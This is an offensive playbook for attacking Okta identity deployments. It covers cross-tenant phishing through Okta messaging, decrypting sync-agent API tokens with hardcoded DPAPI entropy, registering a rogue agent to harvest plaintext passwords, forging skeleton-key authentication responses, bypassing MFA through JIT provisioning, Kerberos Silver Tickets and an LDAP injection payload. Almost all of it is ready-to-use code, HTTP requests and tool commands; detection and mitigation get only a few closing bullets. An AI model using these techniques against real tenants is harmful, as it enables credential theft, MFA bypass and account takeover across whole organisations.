# Identity Provider Platform Attacks (CrossTalk, Agent Credential Theft, LDAP Injection)

## Overview

Okta hybrid identity deployments expose several high-severity attack surfaces:

1. **CrossTalk** — Okta cross-tenant messaging isolation failure allows any Okta admin (including free dev accounts) to send SMS/email to users in any other organization, enabling phishing from legitimate Okta service identity.
2. **Secret Agent** — Okta AD/LDAP sync agents store long-lived SSWS tokens in local config files using weak/reversible encryption. Extracting token allows registering rogue agent intercepting plaintext credentials in real time.
3. **Delegated Auth Kerberos Abuse / Silver Ticket** — compromised AD account can authenticate to Okta via Kerberos (often bypassing MFA). Compromising Okta service account allows forging Silver Tickets to impersonate any AD user on Okta.
4. **LDAP Injection via Okta LDAP Interface** — insufficient username sanitization allows filter metacharacter injection, enabling brute-force protection bypass.

CrossTalk requires only free Okta developer account. All other techniques require prior access.

Severity: **P1** — organization-wide credential theft, MFA bypass, arbitrary user provisioning.

---

## Indicators of Vulnerability (Reconnaissance)

```bash
# Confirm Okta deployment
# *.okta.com, *.oktapreview.com login pages; Okta-specific cookies; Okta CNAME DNS records

# CrossTalk prerequisites
# Any Okta developer account (free at developer.okta.com)
# Target employee phone numbers or email addresses

# Secret Agent prerequisites
# Access to Okta sync agent server
# Read access to agent config files:
#   AD agent:   C:\Program Files (x86)\Okta\Okta AD Agent\OktaAgentService.exe.config
#   LDAP agent: C:\Program Files\Okta\Okta LDAP Agent\
# Installer log (all local users can read): C:\...\Okta...\install.log
#   — may contain plaintext privileged directory account credentials

# Delegated Authentication — check if enabled
dig tenantname.kerberos.okta.com
# Two A records returned = Delegated Auth is active

# LDAP query for Kerberos SPN:
# (servicePrincipalName=HTTP/customername.kerberos.okta.com)

# DPAPI entropy for agent token decryption — hardcoded in binary:
# [174, 53, 167, 191, 10, 250, 125, 232, 223, 147, 248, 86, 65]

# Check delegated auth + provisioning settings (requires Okta admin):
# Okta admin → Directory → Directory Integrations → (select integration)
#   Delegated auth enabled?  → rogue agent intercepts plaintext passwords
#   Password sync enabled?   → rogue agent intercepts plaintext new passwords
#   JIT provisioning enabled? → rogue agent authenticates arbitrary users + bypass MFA

# List registered sync agents:
# Okta admin → Directory → Directory Integrations → Agents tab
```

---

## Variant 1: CrossTalk — Cross-Tenant Phishing via Okta Messaging

Okta SMS/email delivery lacks tenant isolation. Messaging validates only that template exists, not that target user belongs to sending tenant. Free developer accounts have template customization enabled.

Messages delivered from official Okta SMS/email service, appear in victim's existing message thread with Okta — no cross-tenant forensic indicators visible to end user.

```
Step 1: Register free Okta developer account at developer.okta.com

Step 2: Customize SMS/email templates to match target organization
        Match branding, logos, and messaging style

Step 3: Create users in attacker's tenant with victim contact info

Step 4: Trigger message delivery (MFA enrollment, password reset, etc.)
        Messages sent from official Okta service to victim contacts

Step 5: Victim receives message in existing Okta SMS/email thread
        No indication message came from different tenant
```

**Impact:** Phishing from real Okta sender; MFA bypass by tricking users into revealing OTP codes; malware distribution via trusted-looking Okta communications.

**Detection:** No technical indicators visible to end users or standard mail/SMS security tooling. Only Okta-side audit logging shows cross-tenant message origin.

---

## Variant 2: Secret Agent — Sync Agent Token Theft and Credential Interception

Okta AD and LDAP sync agents store long-lived SSWS API token in local config file. Encryption:

- **AD agent**: Windows DPAPI (`CryptUnprotectData`), decryptable by any process running as same service account user or by extracting DPAPI master key
- **LDAP agent**: Proprietary encryption, keys derivable from decompiled .NET agent binary

SSWS token is long-lived, does not rotate automatically, and can be used concurrently w/ original agent.

### SSWS Token Decryption

```powershell
# AD Agent — DPAPI encrypted with hardcoded entropy
$rand = [byte]174,53,167,191,10,250,125,232,223,147,248,86,65
$k = [System.Security.Cryptography.ProtectedData]::Unprotect(
    [System.Convert]::FromBase64String("AQAAANCMnd8BFdERjH..."),
    $rand,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser
)
[System.Text.Encoding]::Unicode.GetString($k)
```

### Malicious Agent Registration

With decrypted SSWS token, register rogue agent:

```
# Fake AD Agent creation with Okta admin access (no server compromise needed):
Step 1: GET /oauth2/authorize?redirect_uri=/oauth-response&response_type=code
              &client_id=cappT0Hfy97F1BoO1UTR&prompt=select_account

Step 2: POST /oauth2/token
        grant_type=api_token&code=[CODE]&client_id=cappT0Hfy97F1BoO1UTR

Step 3: POST /api/1/internal/app/activedirectory/
        Body: <domain name="target.example.com" />

Step 4: POST /api/1/internal/app/activedirectory/[APPID]/agent?name=DC02

Step 5: POST /api/1/internal/app/activedirectory/[APPID]/agent/[AGENTID]/actionResult
        Body: INIT type payload

# Hardcoded Okta AD Agent OAuth client_id: cappT0Hfy97F1BoO1UTR
```

### Credential Interception via Agent API Polling

```http
GET /api/1/internal/app/activedirectory/[APPID]/agent/[AGENTID]/nextAction?agentVersion=1&pollid=anything HTTP/1.1
Host: target.example.com.okta.com
Authorization: SSWS 00OfIl_Gi1rZu1NETmHo6auU6YZEOEn8ZlDhyqstiZ
```

Response when user authenticates (plaintext credentials):

```xml
<action>
    <UserAuth actionId="rpc::...">
        <type>USER_AUTH</type>
        <password>abc123</password>
        <userName>domuser@target.example.com</userName>
    </UserAuth>
</action>
```

### Credential Harvest Scenarios

| Feature enabled | What rogue agent receives |
|---|---|
| Delegated authentication | Plaintext username + password for every login attempt |
| Password sync | Plaintext username + new password for every password change |
| JIT provisioning + delegated auth | Auth requests for all users including Okta-only users (super admin) |

### Skeleton Key via Authentication Response Injection

```http
POST /api/1/internal/app/activedirectory/[APPID]/agent/[AGENTID]/actionResult?responseid=12345 HTTP/1.1
Host: target.example.com.okta.com
Authorization: SSWS [AGENT_TOKEN]
Content-Type: application/xml; charset=utf-8

<agentActionResult>
  <type>USER_AUTH</type>
  <status>SUCCESS</status>
  <message></message>
  <errorCode></errorCode>
  <timestamps>...</timestamps>
  <additionalInfo>{}</additionalInfo>
</agentActionResult>
```

### MFA Bypass via JIT Provisioning

1. Rogue agent receives authentication requests for non-existent users
2. Malicious agent authenticates any username (including non-existent)
3. Authenticating non-existent user provisions them as new Okta user
4. Attacker can specify domain administrator roles during provisioning
5. Because it is user's "first login," no MFA factors enrolled — MFA bypassed
6. JIT provisioning also forwards requests for Okta-only users incl. Okta super admin

### OktaPostExToolkit

```bash
python ./main.py --tenant-domain target.example.com.okta.com \
  --skeleton-key WibbleWobble99 \
  token --api-token 00456b2Lllk2KqjLBvaxANWEgTd7bqjsxjo8aZj0wd \
  --app-id 0oa7c027u2TcJxoki697 \
  --agent-id a537cnm9ldwPILkqP697
```

---

## Variant 3: Post-Exploitation — Kerberos Delegated Auth and Silver Ticket

When Okta Delegated Authentication is enabled, Okta creates Kerberos SPN (`HTTP/tenantname.kerberos.okta.com`) in Active Directory. Users can authenticate to Okta via Kerberos ticket, frequently bypassing MFA policy. Compromised AD account → escalate to Okta SSO access without MFA.

### Delegated Auth — Kerberos TGS Attack

```bash
# Verify Delegated Auth is enabled
dig tenantname.kerberos.okta.com
# Two A records = Delegated Auth active

# Request TGS for compromised AD account
getST.py -spn HTTP/clientname.kerberos.okta.com -dc-ip 1.2.3.4 LAB/compromiseduser

# Inject ticket into browser session
# Add clientname.kerberos.okta.com to Intranet zone (IE/Edge) for Kerberos to work
# Navigate to Kerberos authentication URL → authenticated without MFA
```

### Silver Ticket — Impersonate Any User

```bash
# Requires AES key of Okta service account (Okta only supports AES, not NTLM)

ticketer.py -domain-sid S-1-5-21-... -domain lab.local -dc-ip DC01 \
  -aesKey db22ab9c89f2f0d5... -user-id 1118 \
  -spn HTTP/example.kerberos.okta.com testuser

# Inject ticket into browser session and authenticate to Okta → impersonates testuser
```

---

## Variant 4: LDAP Injection via Okta LDAP Interface

Okta LDAP API passes usernames to backend LDAP server w/ insufficient sanitization. Parentheses + LDAP filter metacharacters interpreted by LDAP server → inject additional filter conditions. Practical impact: brute-force protection counter evasion.

```
# Username field in LDAP authentication request:
username: admin)(|(objectClass=*
```

Causes LDAP filter to evaluate always-true condition, bypassing brute-force counter.

---

## Validation and Impact Demonstration

### CrossTalk

1. Register free Okta developer account
2. Customize SMS template: "Your Okta verification code is: 123456"
3. Create user w/ own test phone number in attacker's tenant
4. Trigger MFA enrollment → message arrives from official Okta SMS shortcode
5. Confirm no cross-tenant indicators in received message

### Secret Agent

1. Locate + read agent config file on AD/LDAP sync server
2. Decrypt SSWS token via DPAPI w/ hardcoded entropy or LDAP decompilation
3. Register second agent using decrypted token
4. Confirm new agent in Okta admin → Directory → Directory Integrations → Agents
5. Poll `/api/1/internal/.../nextAction` while test user authenticates
6. Confirm plaintext credentials appear in XML response

---

## Key Takeaways

- **CrossTalk** requires zero prior access — free Okta developer account sufficient to send authenticated-looking phishing to any Okta org's users. Attack invisible to recipient.
- **Secret Agent** pivots server-level compromise into indefinite credential harvesting. SSWS token long-lived + extraction leaves no immediate trace; only detection artifact = newly registered agent in admin dashboard.
- **DPAPI entropy** for AD agent token is hardcoded (`[174,53,167,191,10,250,125,232,223,147,248,86,65]`), making decryption deterministic.
- **Internal agent API** (`/api/1/internal/`) undocumented but fully functional, returns plaintext passwords in real time.
- **Skeleton key mode** allows any-password auth for all users through hijacked agent — universal credential bypass.
- **Kerberos Delegated Auth** converts AD account compromise into Okta SSO compromise w/ MFA bypass.
- **Silver Ticket** attacks require only Okta service account's AES key (not NTLM).
- **JIT provisioning + delegated auth** = highest-impact combination: authenticate as any user incl. Okta super admin, no MFA on "first login."
- Detection: monitor Okta audit logs for unexpected agent registrations.
- Mitigations: alert on new sync agent registrations, audit/rotate SSWS tokens, restrict JIT provisioning scope, enable Okta ThreatInsight, restrict installer log file permissions.
